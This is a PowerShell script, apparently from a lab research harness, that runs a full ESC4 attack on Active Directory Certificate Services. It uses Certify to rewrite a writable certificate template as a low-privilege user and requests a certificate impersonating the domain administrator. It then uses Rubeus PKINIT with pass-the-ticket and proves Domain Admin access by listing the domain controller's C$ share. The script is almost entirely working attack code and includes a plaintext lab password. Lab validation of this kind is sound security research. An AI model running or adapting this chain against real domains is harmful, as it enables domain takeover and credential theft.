<#
W3B-06-srv01-esc4-windows.ps1
Wave 3 block 2: ESC4 from Windows with Certify 2.0 `manage-template`.

Two things this run has to show:
  1. The flags are toggles, not setters. The template is already Client
     Authentication, so `--client-auth` REMOVES it. The lab runs the research
     file's literal command set and records the consequence.
  2. The full chain afterwards: request as alice with a supplied UPN and SID,
     then PKINIT with Rubeus and proof of Domain Admin.

Runs on SRV01 as the local Administrator; every Certify call runs as LAB\alice
through CreateProcessWithLogonW, Rubeus runs in the harness session (PKINIT
does not need alice's token).
#>

param(
    [string]$Mac,
    [string]$UserName = 'LAB\alice',
    [string]$Password = 'P@ssw0rd-alice',
    [string]$Template = 'ESC4-Writable',
    [string]$Upn = 'administrator@lab.local',
    [string]$TargetUser = 'administrator',
    [string]$Sid = 'S-1-5-21-1111111111-2222222222-3333333333-500',
    [int]$RequestAttempts = 6
)

$ErrorActionPreference = 'Continue'
$work = 'C:\lab\w3\esc4'
New-Item -ItemType Directory -Force -Path $work | Out-Null
$log = "$work\attack-windows.txt"
$cred = New-Object System.Management.Automation.PSCredential(
    $UserName, (ConvertTo-SecureString $Password -AsPlainText -Force))

function T { param([string]$s) $s | Tee-Object -FilePath $log -Append }
"### ESC4 Windows transcript (Certify 2.0 manage-template), $(Get-Date -Format 'dd/MM/yyyy HH:mm:ss') local" | Set-Content -Path $log -Encoding UTF8

function Alice-Certify {
    param([string]$CmdArgs)
    $s = "$work\alice-run.ps1"
    "`$ErrorActionPreference = 'Continue'`n& C:\tools\Certify.exe $CmdArgs`n'exit=' + `$LASTEXITCODE" |
        Set-Content -Path $s -Encoding ASCII
    $o = "$work\alice-out.txt"
    Remove-Item $o -ErrorAction SilentlyContinue
    $p = Start-Process -FilePath 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' `
        -Credential $cred -LoadUserProfile -WindowStyle Hidden -PassThru -Wait `
        -RedirectStandardOutput $o -RedirectStandardError "$work\alice-err.txt" `
        -ArgumentList @('-NoProfile','-NonInteractive','-ExecutionPolicy','Bypass','-File',$s)
    Get-Content $o -Raw
}

T "host: $env:COMPUTERNAME, harness identity: $env:USERNAME"

T ''
T '########## 1. template state before (enum-templates --template) ##########'
T (Alice-Certify "enum-templates --template $Template")

T ''
T '########## 2. the research file literal command set ##########'
$cmd = "manage-template --template $Template --supply-subject --client-auth --manager-approval --authorized-signatures 0"
T "`$ Certify.exe $cmd"
T (Alice-Certify $cmd)

T ''
T '########## 3. template state after the toggles ##########'
T (Alice-Certify "enum-templates --template $Template")

T ''
T '########## 4. re-enable client authentication (the toggle hazard) ##########'
$cmd2 = "manage-template --template $Template --client-auth"
T "`$ Certify.exe $cmd2"
T (Alice-Certify $cmd2)
T (Alice-Certify "enum-templates --template $Template")

T ''
T '########## 5. request as alice with a supplied UPN and SID ##########'
$b64 = $null
for ($i = 1; $i -le $RequestAttempts; $i++) {
    $cmd3 = "request --ca CA01.lab.local\LAB-CA01-CA --template $Template --upn $Upn --sid $Sid"
    T "`$ Certify.exe $cmd3   (attempt $i at $(Get-Date -Format 'HH:mm:ss'))"
    $out = Alice-Certify $cmd3
    # keep the readable part only: the base64 PFX block is thousands of characters
    ($out -split "`r?`n" | Where-Object { $_ -notmatch '^[A-Za-z0-9+/=]{200,}$' }) | ForEach-Object { T "  $_" }
    $cand = ($out -split "`r?`n" | Where-Object { $_ -match '^[A-Za-z0-9+/=]{400,}$' } | Select-Object -First 1)
    if ($cand) { $b64 = $cand; T ("base64 PFX length = {0} characters" -f $cand.Length); break }
    Start-Sleep -Seconds 20
}

if (-not $b64) {
    T 'FAIL: no base64 PFX in Certify output'
} else {
    Set-Content -Path "$work\esc4-admin.b64" -Value $b64 -Encoding ASCII
    T ''
    T '########## 6. PKINIT with Rubeus and proof ##########'
    T "`$ Rubeus.exe asktgt /user:$TargetUser /domain:lab.local /certificate:<base64 PFX> /getcredentials /ptt /nowrap"
    $rb = & C:\tools\Rubeus.exe asktgt /user:$TargetUser /domain:lab.local /certificate:$b64 /getcredentials /ptt /nowrap 2>&1
    $rb | ForEach-Object { T "$_" }
    T ''
    T '--- klist ---'
    (klist 2>&1) | ForEach-Object { T "$_" }
    T ''
    T '--- proof: directory listing of the DC system share with the ticket ---'
    (cmd /c "dir \\dc01.lab.local\c$ 2>&1") | ForEach-Object { T "$_" }
}
Write-Host 'RESULT: ESC4_WINDOWS_DONE'
